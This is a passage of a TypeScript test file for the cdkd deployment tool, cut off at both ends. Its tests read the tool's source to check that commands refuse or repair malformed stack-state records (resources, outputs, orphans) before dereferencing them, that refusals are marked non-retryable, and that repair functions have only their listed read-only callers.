        expect(src, 'scrub no longer skips the lock under --dry-run').toMatch(
          /acquired\s*=\s*!opts\.dryRun/
        );
        expect(src, "scrub's saveState is no longer gated on !opts.dryRun").toMatch(
          /recordsChanged > 0 && !opts\.dryRun/
        );
        expect(
          src,
          'a --dry-run that repaired a malformed bag no longer raises; `--dry-run --fail` would ' +
            'report a CI-green clean run over a record whose resources it never read.'
        ).toContain('malformedRecords.length > 0');
      }
      expect(src, `${file} no longer calls saveState`).toContain('saveState(');

      // Use only spellings present: `indexOf` returns -1 for an absent one, which passes dominance
      // vacuously.
      const view = dominanceView(file, [...RESOURCES_REFUSAL_SPELLINGS, 'hasReadableResources(']);
      const positions = view.spellings
        .map((call) => view.src.indexOf(call))
        .filter((at) => at > -1);
      expect(
        positions.length,
        `${file} contains none of the refusal spellings this fence knows about, so its ` +
          `dominance check would pass over nothing. Add the spelling to ` +
          `RESOURCES_REFUSAL_SPELLINGS.`
      ).toBeGreaterThan(0);
      const refusalAt = Math.max(...positions);
      const derefAt = FIRST_DEREF[file]!;
      const derefIndex = view.src.indexOf(derefAt);
      expect(
        derefIndex,
        `${file} no longer contains its first bag dereference \`${derefAt}\`; this fence's ` +
          `anchor is stale and it is no longer checking dominance.`
      ).toBeGreaterThan(-1);
      expect(
        refusalAt,
        `${file} refuses AFTER its first \`state.resources\` dereference (\`${derefAt}\`), so ` +
          `the raw TypeError still fires one line above the refusal — the exact shape ` +
          `go-to-k/cdkd#3018's first cut shipped.`
      ).toBeLessThan(derefIndex);
    });
  }

  it('cdkd diff and validate consume a repaired record and must not write either', () => {
    const src =
      code('src/cli/commands/diff.ts') +
      code('src/cli/commands/diff-recursive/stack-trees.ts') +
      code('src/cli/commands/validate.ts');
    for (const writer of ['ExportIndexStore', 'LockManager', 'DeploymentEventsStore']) {
      expect(
        src.includes(writer),
        `src/cli/commands/diff.ts now imports ${writer}, which can persist. It consumes ` +
          `records repaired by diff-recursive.ts, so any write from this file can launder a ` +
          `merely-unreadable record into a well-formed empty one.`
      ).toBe(false);
    }
    expect(
      src.includes('saveState('),
      `src/cli/commands/diff.ts now writes state. It receives records repaired by ` +
        `diff-recursive.ts's loadStateOrEmpty, so writing one back would save a well-formed ` +
        `empty bag over a merely-unreadable record — the laundering go-to-k/cdkd#3018's fix ` +
        `refuses everywhere else.`
    ).toBe(false);
  });

  for (const file of REPAIR) {
    it(`${file} REPAIRS — it never writes`, () => {
      const src = code(file);
      expect(src).toContain('repairMalformedResourcesForReadOnly(');
      expect(src).toContain('malformedResourcesWarning(');
      expect(
        src.includes('repairMalformedResourceEntriesForReadOnly('),
        `${file} repairs the BAG but not its ENTRIES; hasReadableResources tests the bag, so ` +
          `{"resources": {"R": null}} survives that repair and throws at the first entry read.`
      ).toBe(true);
      expect(src).toContain('malformedResourceEntriesWarning(');
      expect(
        src.includes('saveState('),
        `${file} now writes state, so repairing a malformed bag there can launder the record ` +
          `— it must refuse instead.`
      ).toBe(false);
    });
  }

  it('src/provisioning/providers/nested-stack-provider.ts REFUSES a malformed CHILD resources bag', () => {
    const file = 'src/provisioning/providers/nested-stack/delete.ts';
    const src = code(file);
    expect(
      nestedStackProviderFamilyCode().includes('saveState('),
      `${file} now writes state directly; move it into REFUSE.`
    ).toBe(false);
    expect(
      src.includes('refuseMalformedResourcesForDestroy('),
      `${file} counts the CHILD's resources bag before handing the record to the destroy ` +
        `runner, so a null or absent child bag dies on a bare TypeError one call above the ` +
        `runner's own guard.`
    ).toBe(true);
    expect(
      src.includes('repairMalformedResourcesForReadOnly'),
      `${file} repairs the child's bag, which reports a damaged child as an EMPTY stack to the ` +
        `destroy that follows.`
    ).toBe(false);
    const derefAt = 'Object.keys(childStateData.state.resources).length';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${file} no longer contains \`${derefAt}\`; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    const refusalAt = src.search(/refuseMalformedResourcesForDestroy\(\s*childStateData\.state/);
    expect(
      refusalAt,
      `${file} refuses AFTER counting the child's bag, so the count this guard exists to ` +
        `precede has already run.`
    ).toBeGreaterThan(-1);
    expect(refusalAt).toBeLessThan(derefIndex);
    const handoffAt = src.indexOf('runDestroyForStack(childStackName');
    expect(handoffAt, `${file} no longer hands the child record to the runner.`).toBeGreaterThan(-1);
    expect(
      refusalAt,
      `${file} refuses AFTER entering the child destroy.`
    ).toBeLessThan(handoffAt);
  });

  it('src/cli/commands/diff-recursive.ts repairs `outputs` BEFORE anything reads it', () => {
    const file = 'src/cli/commands/diff-recursive.ts';
    const src = code(file);
    expect(
      src.includes('repairMalformedOutputsForReadOnly('),
      `${file} no longer repairs a malformed 'outputs' bag at the load, so a hand-edited ` +
        `record whose outputs hold a string previews one phantom REMOVE row per character.`
    ).toBe(true);
    expect(
      src.includes('malformedOutputsWarning('),
      `${file} repairs the 'outputs' bag silently. An empty bag is indistinguishable from a ` +
        `record that exports nothing, so every output reads as an ADD with no sign the record ` +
        `is damaged.`
    ).toBe(true);

    const derefAt = 'currentState.outputs';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${file} no longer contains \`${derefAt}\`; this fence's anchor is stale and it is no ` +
        `longer checking dominance.`
    ).toBeGreaterThan(-1);
    expect(
      src.indexOf('repairMalformedOutputsForReadOnly('),
      `${file} repairs the 'outputs' bag AFTER its first \`${derefAt}\` read, so the stored-key ` +
        `lookups still run against the unrepaired container — the shape go-to-k/cdkd#3018's ` +
        `first cut shipped for the resources bag.`
    ).toBeLessThan(derefIndex);
  });

  const REFUSAL_SPELLINGS = [
    'refuseMalformedOutputs(',
    'refuseMalformedOutputsForDestroy(',
    'refuseMalformedNestedChildOutputs(',
  ];

  it('REFUSAL_SPELLINGS names every outputs refusal the module exports', () => {
    const moduleSrc = familyCode();
    const exported = [...moduleSrc.matchAll(/export function (refuseMalformed\w*Outputs\w*)\(/g)]
      .map((m) => `${m[1]!}(`)
      .sort();
    expect(exported.length, 'the grep stopped matching; this fence is reading nothing').toBe(3);
    expect([...REFUSAL_SPELLINGS].sort()).toEqual(exported);
  });

  const OUTPUTS_REFUSE = [
    'src/cli/commands/scrub.ts',
    'src/cli/commands/import.ts',
    'src/cli/commands/orphan.ts',
    'src/deployment/deploy-engine/deploy-flow.ts',
    'src/cli/commands/destroy-runner.ts',
  ];

  const FIRST_OUTPUTS_USE: Record<string, string> = {
    'src/cli/commands/scrub.ts': 'state.outputs ?? {}',
    'src/cli/commands/import.ts': 'existingState?.outputs',
    'src/cli/commands/orphan.ts': 'rewriteResourceReferences(',
    'src/deployment/deploy-engine/deploy-flow.ts': 'currentState.outputs',
    'src/cli/commands/destroy-runner.ts': 'mayPublishImportedExports(state)',
  };

  it('rollback.ts is OUT of the outputs population because it reads no outputs', () => {
    const src = code('src/cli/commands/rollback.ts');
    expect(
      src.includes('.outputs'),
      'src/cli/commands/rollback.ts now reads `outputs`. It calls saveState, so it must refuse a ' +
        'malformed bag: add it to OUTPUTS_REFUSE with its first dereference as the anchor.'
    ).toBe(false);
    expect(src, 'rollback.ts no longer calls saveState').toContain('saveState(');
  });

  for (const file of OUTPUTS_REFUSE) {
    it(`${file} REFUSES a malformed \`outputs\` bag — it can saveState`, () => {
      const src = code(file);
      const refuses =
        REFUSAL_SPELLINGS.some((call) => src.includes(call)) ||
        (src.includes('hasReadableOutputs(') && src.includes('malformedOutputsRefusalMessage('));
      expect(
        refuses,
        `${file} calls saveState and reads the outputs bag, so a malformed one must be REFUSED, ` +
          `not repaired: this command rebuilds the bag before saving, so a string is written ` +
          `back as a well-formed map and the damaged record is laundered permanently. Call ` +
          `refuseMalformedOutputs(), or branch on hasReadableOutputs() and raise your own class ` +
          `around malformedOutputsRefusalMessage().`
      ).toBe(true);

      if (file !== 'src/cli/commands/scrub.ts') {
        expect(
          src.includes('repairMalformedOutputsForReadOnly'),
          `${file} repairs a malformed outputs bag but can also WRITE state.`
        ).toBe(false);
      } else {
        expect(
          src,
          'scrub no longer carries the outputs repair out to its caller; `--dry-run --fail` ' +
            'would exit 0 over a record whose outputs it replaced with {}.'
        ).toContain('malformedOutputs');
        expect(
          src,
          'the outputs finding no longer reaches the audited-record refusal.'
        ).toContain('malformedOutputRecords.length > 0');
        const builderAt = src.indexOf('function malformedRecordsAuditedError');
        expect(
          builderAt,
          'malformedRecordsAuditedError was renamed; this fence is reading nothing.'
        ).toBeGreaterThan(-1);
        const builder = src.slice(builderAt, src.indexOf('\nfunction ', builderAt + 1));
        expect(
          builder,
          'the audited-record refusal no longer has an orphans sentence, so a run that audited ' +
            'a record with an unreadable orphans container reports it clean.'
        ).toContain('orphan list');
        expect(
          builder,
          'the orphans list is not a parameter of the audited-record refusal, so its sentence ' +
            'cannot name the records it covers.'
        ).toContain('orphanStackNames');
        const callSites = src.split('malformedRecordsAuditedError(').length - 2;
        expect(callSites, 'the audited-record refusal lost a call site').toBeGreaterThanOrEqual(2);
        expect(
          src.split('malformedOrphanRecords\n').length - 1 + src.split('malformedOrphanRecords,').length - 1,
          'a call site no longer passes the orphans list, so that run reports a clean record it ' +
            'could not read.'
        ).toBeGreaterThanOrEqual(callSites);
      }

      expect(src, `${file} no longer calls saveState`).toContain('saveState(');

      if (file === 'src/cli/commands/scrub.ts') {
        expect(
          src,
          'scrub lists malformed records with a bare join, so a stack name reaches the refusal ' +
            'unsanitized and uncapped.'
        ).not.toMatch(/\$\{(stackNames|outputStackNames)\.join\(/);
        expect(
          src,
          'scrub no longer renders the audited-record name list through a sanitizing, capping, ' +
            'BOUNDED helper, so a stack name can reach the refusal unbounded — or, hand-quoted, ' +
            'forge extra list entries.'
        ).toMatch(/names\.map\(\(n\) => displayIdent\(n\)\)/);
      }

      const outputsSpellings = [...REFUSAL_SPELLINGS, 'hasReadableOutputs('];
      const view = dominanceView(file, outputsSpellings, outputsSpellings);
      const positions = view.spellings
        .map((call) => view.src.indexOf(call))
        .filter((at) => at > -1);
      expect(
        positions.length,
        `${file} contains none of the refusal spellings this fence knows about, so its ` +
          `dominance check would pass over nothing. Add the spelling to REFUSAL_SPELLINGS.`
      ).toBeGreaterThan(0);
      const refusalAt = Math.max(...positions);
      const derefAt = FIRST_OUTPUTS_USE[file]!;
      const derefIndex = view.src.indexOf(derefAt);
      expect(
        derefIndex,
        `${file} no longer contains its first outputs use \`${derefAt}\`; this fence's anchor ` +
          `is stale and it is no longer checking dominance.`
      ).toBeGreaterThan(-1);
      expect(
        refusalAt,
        `${file} refuses AFTER its first \`outputs\` use (\`${derefAt}\`), so the bag is already ` +
          `read — or rebuilt — one line above the refusal.`
      ).toBeLessThan(derefIndex);
    });
  }

  it('src/provisioning/providers/nested-stack-provider.ts REFUSES — its caller persists the result', () => {
    const file = 'src/provisioning/providers/nested-stack/outputs.ts';
    const src = code(file);
    expect(
      nestedStackProviderFamilyCode().includes('saveState('),
      `${file} now writes state directly; move it into OUTPUTS_REFUSE.`
    ).toBe(false);
    expect(
      src.includes('refuseMalformedNestedChildOutputs('),
      `${file} rebuilds the PARENT's Outputs.<Key> attributes from the CHILD's bag and the ` +
        `parent's deploy PERSISTS them, so a malformed child bag must be refused rather than ` +
        `walked — 'Object.entries' turns a six-character bag into six fabricated attributes ` +
        `that Fn::GetAtt then resolves into live AWS calls.`
    ).toBe(true);
    expect(
      src.includes('repairMalformedOutputsForReadOnly'),
      `${file} repairs the child's bag, which puts a well-formed fabricated attribute set into ` +
        `the parent's record with nothing left to say the child was damaged.`
    ).toBe(false);
    const derefAt = 'childStateData.state.outputs';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${file} no longer contains \`${derefAt}\`; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    expect(src.indexOf('refuseMalformedNestedChildOutputs(')).toBeLessThan(derefIndex);
  });

  it('src/deployment/intrinsic-resolver/stack-output.ts REFUSES its Fn::GetStackOutput read', () => {
    const file = 'src/deployment/intrinsic-resolver/stack-output.ts';
    const src = code(file);
    expect(
      src.includes('hasReadableOutputs('),
      `${file} no longer tests the producer's bag through the shared predicate, so an ` +
        `Fn::GetStackOutput can again resolve one CHARACTER of a damaged record as its value.`
    ).toBe(true);
    expect(
      src.includes('new MalformedProducerRecordRefusalError('),
      `${file} no longer raises the dedicated class, so 'cdkd scrub' can no longer tell this ` +
        `refusal from its user-fixable siblings and refuses the whole consumer stack.`
    ).toBe(true);
    const derefAt = 'stateData.state.outputs';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${file} no longer contains \`${derefAt}\`; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    expect(
      src.indexOf('hasReadableOutputs('),
      `${file} tests the bag AFTER reading it, so the fabricated key list is already built.`
    ).toBeLessThan(derefIndex);
  });

  const OUTPUTS_LOCAL_REPAIR = [
    'src/cli/commands/local-state-loader.ts',
    'src/local/s3-local-state-provider.ts',
  ];

  for (const file of OUTPUTS_LOCAL_REPAIR) {
    it(`${file} REPAIRS and WARNS — it writes no state record`, () => {
      const src = code(file);
      expect(
        src.includes('saveState('),
        `${file} now writes a state record, so reading a damaged bag as empty can launder it — ` +
          `it must refuse instead.`
      ).toBe(false);
      expect(
        src.includes('hasReadableOutputs(') || src.includes('repairMalformedOutputsForReadOnly('),
        `${file} no longer tests the bag through the shared predicate, so 'Object.entries' / ` +
          `'in' walk a string or a list and fabricate one local output per character.`
      ).toBe(true);
      expect(
        src.includes('malformedLocalOutputsWarning('),
        `${file} reads a damaged bag as EMPTY silently. An empty map is indistinguishable from ` +
          `a stack that publishes no outputs, so nothing ever names the damaged record.`
      ).toBe(true);
      expect(
        REFUSAL_SPELLINGS.some((call) => src.includes(call)),
        `${file} REFUSES a damaged bag. It is a read-only local path, and refusing there makes ` +
          `a 'cdkd local' run unusable over a record the user may not own.`
      ).toBe(false);
    });
  }

  it('the local loader keeps `Object.hasOwn`, not `in`, for its template-controlled key', () => {
    const src = code('src/cli/commands/local-state-loader.ts');
    expect(src).toContain('Object.hasOwn(outputs, outputName)');
    expect(
      /\boutputName in /.test(src),
      `src/cli/commands/local-state-loader.ts is back to an 'in' membership test on a ` +
        `template-controlled key.`
    ).toBe(false);
  });

  it('src/state/export-index-store.ts fails CLOSED and SAYS so, refusing nothing', () => {
    const src = code('src/state/export-index-store.ts');
    expect(
      src.includes('hasReadableExportSet('),
      `the exports-index rebuild no longer tests the producer record's export set, so a ` +
        `hand-edited one publishes a fabricated export per character into the shared index.`
    ).toBe(true);
    expect(
      src.includes('malformedExportSourceWarning('),
      `the exports-index rebuild drops a damaged producer SILENTLY. An empty contribution is ` +
        `indistinguishable from a stack that exports nothing, so the next Fn::ImportValue miss ` +
        `names the CONSUMER and nothing ever names this record.`
    ).toBe(true);
    expect(
      src.includes('refuseMalformedOutputs('),
      `the exports-index rebuild now REFUSES on a malformed record, which takes every other ` +
        `stack's Fn::ImportValue resolution down with it.`
    ).toBe(false);
  });

  it('src/analyzer/outputs-diff.ts admits the stored bag through the SHARED predicate', () => {
    const dir = 'src/analyzer/outputs-diff/';
    const modules = readdirSync(join(repoRoot, dir), { recursive: true, encoding: 'utf8' })
      .filter((name) => name.endsWith('.ts'))
      .map((name) => `${dir}${name.split('\\').join('/')}`);
    expect(modules.length, `${dir} holds no modules`).toBeGreaterThan(0);
    const declaring = ['src/analyzer/outputs-diff.ts', ...modules].filter((file) =>
      code(file).includes('export function computeOutputsDiff')
    );
    expect(declaring, 'computeOutputsDiff was renamed; this fence reads its body').toHaveLength(1);
    const src = code(declaring[0]!);
    const at = src.indexOf('export function computeOutputsDiff');
    expect(at, 'computeOutputsDiff was renamed; this fence reads its body').toBeGreaterThan(-1);
    const next = src.indexOf('\nexport ', at + 1);
    const body = next === -1 ? src.slice(at) : src.slice(at, next);
    expect(
      /isReadableBag\(\s*current\s*\)/.test(body),
      `computeOutputsDiff no longer tests the stored bag with isReadableBag. A bare \`?? {}\` ` +
        `covers null and undefined only, so a string or a list is enumerated and fabricates one ` +
        `REMOVE row per character or element (go-to-k/cdkd#3189).`
    ).toBe(true);
    expect(
      /currentBag\s*=\s*current\s*\?\?/.test(body),
      `computeOutputsDiff is back to \`current ?? {}\` for the stored bag.`
    ).toBe(false);
    expect(
      /from '(\.\.\/)+state\/malformed-resources-bag\.js'/.test(src),
      `${declaring[0]} no longer imports the shared predicate.`
    ).toBe(true);
  });
});

describe('the retried refusals are marked non-retryable (issue #3207)', () => {
  const RETRIED = [
    ['destroy outputs', () => refuseMalformedOutputsForDestroy({ outputs: 'abcdef' as unknown as Record<string, unknown> }, 'S', 'us-east-1')],
    ['nested child outputs', () => refuseMalformedNestedChildOutputs({ outputs: 'abcdef' as unknown as Record<string, unknown> }, 'P~C', 'us-east-1')],
    ['deploy outputs', () => refuseMalformedOutputs({ outputs: 'abcdef' as unknown as Record<string, unknown> }, 'S', 'us-east-1')],
    ['destroy resources', () => refuseMalformedResourcesForDestroy(state('abcdef'), 'S', 'us-east-1')],
    ['deploy resources', () => refuseMalformedResourcesForDeploy(state('abcdef'), 'S', 'us-east-1')],
    ['resource properties', () => refuseMalformedResourceProperties(state({ A: { physicalId: 'p', resourceType: 'T', properties: 'x' } }), 'S', 'us-east-1')],
    ['deploy resource entries', () => refuseMalformedResourceEntriesForDeploy(state({ A: null }), undefined, undefined)],
    ['destroy resource entries', () => refuseMalformedResourceEntriesForDestroy(state({ A: null }), 'S', 'us-east-1')],
    ['destroy resource properties', () => refuseMalformedResourcePropertiesForDestroy(state({ A: { physicalId: 'p', resourceType: 'T', properties: 'x' } }), 'S', 'us-east-1')],
    ['orphans container', () => refuseMalformedOrphans({ orphans: 'abc' as unknown as StackState['orphans'] }, 'S', 'us-east-1')],
    ['destroy orphans container', () => refuseMalformedOrphansForDestroy({ orphans: 'abc' as unknown as StackState['orphans'] }, 'S', 'us-east-1')],
    ['orphan rows', () => refuseMalformedOrphanRecords({ orphans: [5] as unknown as StackState['orphans'] }, 'S', 'us-east-1')],
    ['destroy orphan rows', () => refuseMalformedOrphanRecordsForDestroy({ orphans: [5] as unknown as StackState['orphans'] }, 'S', 'us-east-1')],
    ['divergent record region', () => refuseDivergentRecordRegionForDestroy(state({ A: { physicalId: 'p', resourceType: 'T' } }), 'S', 'us-east-1', 'eu-west-1')],
  ] as const;

  const UNMARKED: Record<string, string> = {
    'refuseMalformedState(':
      'its callers are `cdkd import`, `cdkd orphan`, `cdkd rollback`, `cdkd state ' +
      'refresh-observed` and `cdkd drift --accept` / `--revert`, none of which wraps the call ' +
      'in withRetry — so the marker would fence nothing. Revisit if a retrying caller is added.',
    'refuseMalformedResourcePropertiesForOrphan(':
      'go-to-k/cdkd#3318. Its ONE caller is `cdkd orphan`, raising from the command body beside ' +
      'the exempt sibling above — `rewriteResourceReferences` is called from nowhere else, so ' +
      'no withRetry encloses it and the marker would fence nothing. Revisit if a retrying ' +
      'caller is added.',
    'refuseMalformedResourcePropertiesForDrift(':
      'go-to-k/cdkd#3315. Its ONE caller is `cdkd drift --accept` / `--revert`, raising at the ' +
      'load beside refuseMalformedResourceEntries — drift retries only the provider update, well ' +
      'after this refusal. Revisit if a retrying caller is added.',
    'refuseMalformedResourceEntriesForOrphan(':
      'go-to-k/cdkd#3350. Its ONE caller is `cdkd orphan`, raising from the command body beside ' +
      'refuseMalformedResourcePropertiesForOrphan, with no withRetry around it. Revisit if a ' +
      'retrying caller is added.',
    'refuseMalformedResourceAttributesForOrphan(':
      'go-to-k/cdkd#3345. Its ONE caller is `cdkd orphan`, raising from the command body beside ' +
      'refuseMalformedResourcePropertiesForOrphan, with no withRetry around it. Revisit if a ' +
      'retrying caller is added.',
    'refuseMalformedOrphansForOrphan(':
      'go-to-k/cdkd#3344. Its ONE caller is `cdkd orphan`, raising from the command body beside ' +
      'refuseMalformedResourcePropertiesForOrphan, with no withRetry around it. Revisit if a ' +
      'retrying caller is added.',
    'refuseMalformedResourceEntries(':
      'its callers are `cdkd state refresh-observed` (the multi-stack pre-check and the per-stack ' +
      'refresh) and `cdkd drift --accept` / `--revert`, none of which wraps the call in withRetry ' +
      '— drift retries only the provider update, well after this refusal. Revisit if a retrying ' +
      'caller is added.',
    'refuseMalformedResourceEntriesForImport(':
      'go-to-k/cdkd#3202. Its ONE caller is the selective `cdkd import`, raising from the command ' +
      'body before the lock and before any provider import, with no withRetry around it. Revisit ' +
      'if a retrying caller is added.',
    'refuseMalformedResourcesForExport(':
      'go-to-k/cdkd#4181. Its ONE caller is `cdkd export`, raising at the root state load and ' +
      'over every nested tree node (under the root lock), with no withRetry around it. Revisit ' +
      'if a retrying caller is added.',
    'refuseMalformedResourcePropertiesForExport(':
      'go-to-k/cdkd#3315, the export half. Its ONE caller is `cdkd export`, raising beside ' +
      'refuseMalformedResourcesForExport, with no withRetry around it. ' +
      'Revisit if a retrying caller is added.',
    'refuseMalformedResourceEntriesForImportSave(':
      'go-to-k/cdkd#3202. Its ONE caller is `cdkd import`, raising from the command body on the ' +
      'assembled map, after the per-row provider imports and before the save, with no withRetry ' +
      'around it. Revisit if a retrying caller is added.',
  };

  it('every refusal the module exports is either marked or a NAMED exception', () => {
    const moduleSrc = familyCode();
    const exported = [...moduleSrc.matchAll(/export function (refuse[A-Z]\w*)\(/g)].map(
      (m) => `${m[1]!}(`
    );
    expect(exported.length, 'the grep stopped matching; this fence is reading nothing').toBe(25);
    expect(exported).toContain('refuseDivergentRecordRegionForDestroy(');
    const marked = exported.filter((name) => {
      const decl = `export function ${name.slice(0, -1)}(`;
      const fileSrc = familyCodeDeclaring(decl);
      const at = fileSrc.indexOf(decl);
      const end = fileSrc.indexOf('\nexport function ', at + 1);
      const body = fileSrc.slice(at, end === -1 ? undefined : end);
      return body.includes('markNonRetryable(');
    });
    const unmarked = exported.filter((n) => !marked.includes(n));
    expect(
      unmarked.sort(),
      'a refusal is neither marked non-retryable nor listed in UNMARKED with a reason. Every ' +
        'one of these decides from a PERSISTED record, so a retry cannot change the verdict, ' +
        'while the message interpolates identifiers a SUBSTRING-matching classifier reads as ' +
        'transient (issue #1838).'
    ).toEqual(Object.keys(UNMARKED).sort());
    for (const [name, reason] of Object.entries(UNMARKED)) {
      expect(reason.length, `${name}'s exemption has no stated reason`).toBeGreaterThan(40);
    }
    expect(RETRIED.length, 'RETRIED no longer drives every marked refusal').toBe(marked.length);
  });

  it.each(RETRIED)('%s refuses with the non-retryable marker set', (_label, raise) => {
    let thrown: unknown;
    try {
      raise();
    } catch (e) {
      thrown = e;
    }
    expect(thrown, 'the refusal did not fire, so the marker assertion is vacuous').toBeDefined();
    expect(isMarkedNonRetryable(thrown)).toBe(true);
  });

  it.each(RETRIED)('%s: the family raises nothing for a readable bag', (_label, _raise) => {
    expect(() => refuseMalformedOutputsForDestroy({ outputs: { A: 'v' } }, 'S', 'us-east-1')).not.toThrow();
    expect(() =>
      refuseMalformedNestedChildOutputs({ outputs: { A: 'v' } }, 'P~C', 'us-east-1')
    ).not.toThrow();
  });
});

describe('every repair the module exports is classified and has its read-only callers (go-to-k/cdkd#3504)', () => {
  function repairUses(
    relPath: string,
    { skipSameNameReexports = false }: { skipSameNameReexports?: boolean } = {}
  ): { calls: Set<string>; mentions: Set<string> } {
    const sf = ts.createSourceFile(
      relPath,
      readFileSync(join(repoRoot, relPath), 'utf8'),
      ts.ScriptTarget.Latest,
      true
    );
    const diagnostics = (sf as unknown as { parseDiagnostics?: unknown }).parseDiagnostics;
    if (!Array.isArray(diagnostics)) throw new Error('parseDiagnostics is gone; scan REFUSED');
    if (diagnostics.length > 0) {
      throw new Error(`${relPath}: ${diagnostics.length} parse diagnostic(s) — scan REFUSED`);
    }
    const calls = new Set<string>();
    const mentions = new Set<string>();
    const visit = (node: ts.Node): void => {
      const named =
        ts.isIdentifier(node) ||
        ((ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) &&
          ts.isElementAccessExpression(node.parent) &&
          node.parent.argumentExpression === node);
      if (named && node.text.startsWith('repairMalformed')) {
        const parent = node.parent;
        const isDeclarationName =
          (ts.isFunctionDeclaration(parent) || ts.isVariableDeclaration(parent)) &&
          parent.name === node;
        const isSameNameReexport =
          skipSameNameReexports &&
          ts.isExportSpecifier(parent) &&
          parent.propertyName === undefined &&
          ts.isExportDeclaration(parent.parent.parent) &&
          parent.parent.parent.moduleSpecifier !== undefined &&
          ts.isStringLiteral(parent.parent.parent.moduleSpecifier) &&
          parent.parent.parent.moduleSpecifier.text.startsWith('./malformed-resources-bag/');
        if (!isDeclarationName && !isSameNameReexport) {
          mentions.add(node.text);
          const callee =
            (ts.isPropertyAccessExpression(parent) && parent.name === node) ||
            ts.isElementAccessExpression(parent)
              ? parent
              : node;
          if (ts.isCallExpression(callee.parent) && callee.parent.expression === callee) {
            calls.add(node.text);
          }
        }
      }
      ts.forEachChild(node, visit);
    };
    visit(sf);
    return { calls, mentions };
  }

  async function repairExports(): Promise<string[]> {
    const mod = await import('../../../src/state/malformed-resources-bag.js');
    return Object.keys(mod).filter((name) => name.startsWith('repairMalformed'));
  }

  it('partitions the repairs by container, each class asserted exactly', async () => {
    const exported = await repairExports();
    // A literal on purpose: a count derived from the list it guards cannot fail.
    expect(
      exported.length,
      `a repair was added or removed; classify it below. Exported: ${exported.join(', ')}`
    ).toBe(6);

    const outputs = exported.filter((n) => /Outputs(?:[A-Z]|$)/.test(n));
    const properties = exported.filter((n) => n.includes('ResourceProperties'));
    const entries = exported.filter((n) => n.includes('ResourceEntries'));
    const attributes = exported.filter((n) => n.includes('ResourceAttributes'));
    const orphans = exported.filter((n) => n.startsWith('repairMalformedOrphan'));
    const resources = exported.filter(
      (n) =>
        !outputs.includes(n) &&
        !properties.includes(n) &&
        !entries.includes(n) &&
        !attributes.includes(n) &&
        !orphans.includes(n)
    );
    expect(outputs).toEqual(['repairMalformedOutputsForReadOnly']);
    expect(properties).toEqual(['repairMalformedResourcePropertiesForReadOnly']);
    expect(entries).toEqual(['repairMalformedResourceEntriesForReadOnly']);
    expect(attributes).toEqual([]);
    expect([...orphans].sort()).toEqual([
      'repairMalformedOrphanRecordsForReadOnly',
      'repairMalformedOrphansForReadOnly',
    ]);
    expect(resources, 'a repair belongs to no known container').toEqual([
      'repairMalformedResourcesForReadOnly',
    ]);
  });

  const REPAIR_CALLERS: Record<string, readonly string[]> = {
    repairMalformedResourcesForReadOnly: [
      'src/cli/commands/diff-recursive/load-state.ts',
      'src/cli/commands/drift/detect.ts',
      'src/cli/commands/scrub/stack.ts',
      'src/cli/commands/state/resources.ts',
      'src/cli/commands/state/show-containers.ts',
      'src/local/s3-local-state-provider.ts',
    ],
    repairMalformedOutputsForReadOnly: [
      'src/cli/commands/diff-recursive/load-state.ts',
      'src/cli/commands/scrub/stack.ts',
      'src/local/s3-local-state-provider.ts',
    ],
    repairMalformedOrphansForReadOnly: [
      'src/cli/commands/diff-recursive/load-state.ts',
      'src/cli/commands/scrub/stack.ts',
    ],
    repairMalformedOrphanRecordsForReadOnly: ['src/cli/commands/scrub/stack.ts'],
    repairMalformedResourcePropertiesForReadOnly: [
      'src/cli/commands/diff-recursive/load-state.ts',
      'src/cli/commands/diff-recursive/orphan-splice.ts',
      'src/cli/commands/drift/detect.ts',
    ],
    repairMalformedResourceEntriesForReadOnly: [
      'src/cli/commands/diff-recursive/load-state.ts',
      'src/cli/commands/drift/detect.ts',
      'src/cli/commands/scrub/stack.ts',
      'src/local/s3-local-state-provider.ts',
    ],
  };

  it('every repair has exactly its named read-only callers in src/', async () => {
    const exported = await repairExports();
    expect(Object.keys(REPAIR_CALLERS).sort(), 'REPAIR_CALLERS no longer names every repair').toEqual(
      [...exported].sort()
    );
    const listed = spawnSync('git', ['grep', '-l', 'repairMalformed', '--', 'src'], {
      cwd: repoRoot,
      encoding: 'utf8',
    })
      .stdout.split('\n')
      .filter((file) => file !== '' && file !== 'src/state/malformed-resources-bag.ts');
    expect(listed.length, 'the grep stopped matching; this fence is reading nothing').toBeGreaterThan(3);
    const calls: Record<string, string[]> = {};
    const mentions: Record<string, string[]> = {};
    for (const file of listed) {
      const uses = repairUses(file);
      for (const name of uses.calls) (calls[name] ??= []).push(file);
      for (const name of uses.mentions) (mentions[name] ??= []).push(file);
    }
    for (const name of exported) {
      const expected = [...REPAIR_CALLERS[name]!].sort();
      expect(
        [...(calls[name] ?? [])].sort(),
        `${name}'s callers changed: a repair with no caller is dead, and a new caller must be ` +
          `read-only on the path that calls it before it is named in REPAIR_CALLERS.`
      ).toEqual(expected);
      expect(
        [...(mentions[name] ?? [])].sort(),
        `${name} is named by a file that does not call it by name — an aliased import or a ` +
          `reference passed as a value is still a caller, and must be read-only and listed.`
      ).toEqual(expected);
    }
  });

  it('the module uses no repair itself, so no wrapper export reaches one unlisted', () => {
    const files = malformedBagSourceFiles();
    expect(files.length, 'the family listing lost its companion directory').toBeGreaterThanOrEqual(12);
    for (const file of files) {
      const uses = repairUses(file, {
        skipSameNameReexports: file === 'src/state/malformed-resources-bag.ts',
      });
      expect(
        [...uses.mentions].sort(),
        `${file} now uses a repair internally; its callers are no longer only the files ` +
          'REPAIR_CALLERS names.'
      ).toEqual([]);
    }
    expect(repairUses('src/state/malformed-resources-bag.ts').mentions.size).toBeGreaterThan(0);
    expect(repairUses('src/cli/commands/scrub/stack.ts').calls.has('repairMalformedOrphanRecordsForReadOnly')).toBe(
      true
    );
  });
});

function withProperties(properties: unknown, extra: Record<string, unknown> = {}): StackState {
  return state({
    A: { physicalId: 'p', resourceType: 'T', properties },
    ...extra,
  });
}

describe('unreadableResourcePropertyBags (issue go-to-k/cdkd#3191)', () => {
  for (const [label, value] of UNREADABLE) {
    it(`names an entry whose bag is ${label}`, () => {
